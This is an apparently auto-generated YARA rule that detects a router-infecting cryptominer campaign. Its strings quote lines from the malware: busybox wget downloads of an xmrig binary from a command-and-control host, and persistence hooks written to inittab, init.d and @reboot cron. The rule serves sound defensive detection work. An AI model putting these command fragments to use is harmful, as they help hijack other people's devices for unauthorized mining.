rule Sightlines_tlsh_d301fd6b_unknown
{
    meta:
        author = "Sightlines (automatically generated)"
        description = "Strings shared by the samples of campaign tlsh-d301fd6b"
        date = "2026-12-06"
        campaign = "tlsh-d301fd6b"
        family = ""
        hash = "213bd1a9ed74e130b2f8124272fc416e2a918e23f806858ad1d5cd85bd795410"
        reference = "https://sourcediver42.github.io/sightlines/campaigns/tlsh-d301fd6b.json"
        license = "Detection Rule License (DRL) 1.1"
    strings:
        $s0 = "  elif command -v busybox >/dev/null 2>&1; then busybox wget -q -O /tmp/xmrig http://'$C2'/'$XMRIG';" ascii
        $s1 = "  elif command -v busybox >/dev/null 2>&1; then busybox wget -q -O \"$2\" \"http://$C2/$1\";" ascii
        $s2 = "echo \"DONE_INFECTED $ARCH [bin=$XPATH hooked=$HOOKED]\"" ascii
        $s3 = "# Usage: sh install_router.sh <C2> <WALLET> [POOL]" ascii
        $s4 = "CORES=$(grep -c '^processor' /proc/cpuinfo 2>/dev/null || echo 1)" ascii
        $s5 = "cp -f /tmp/xmrig.dl \"$XPATH\" 2>/dev/null || mv -f /tmp/xmrig.dl \"$XPATH\" 2>/dev/null" ascii
        $s6 = "  echo 'sh /etc/miner_boot.sh 2>/dev/null &' >> /etc/inittab 2>/dev/null && HOOKED=1" ascii
        $s7 = "  echo \"$BOOT\" > /etc/init.d/miner 2>/dev/null && chmod +x /etc/init.d/miner 2>/dev/null && HOOKED=1" ascii
        $s8 = "  x86_64|amd64|AMD64|i[3-6]86) XMRIG=\"xmrig-amd64\";;" ascii
        $s9 = "  (crontab -l 2>/dev/null | grep -v 'miner_boot'; echo '@reboot sh /etc/miner_boot.sh 2>/dev/null &'" ascii
        $s10 = "# Avoids `[` (broken on some TP-Link bash) and awk int() (fragile). Uses case only." ascii
        $s11 = "echo \"$BOOT\" > /etc/miner_boot.sh 2>/dev/null" ascii
    condition:
        filesize < 1048576 and 6 of them
}
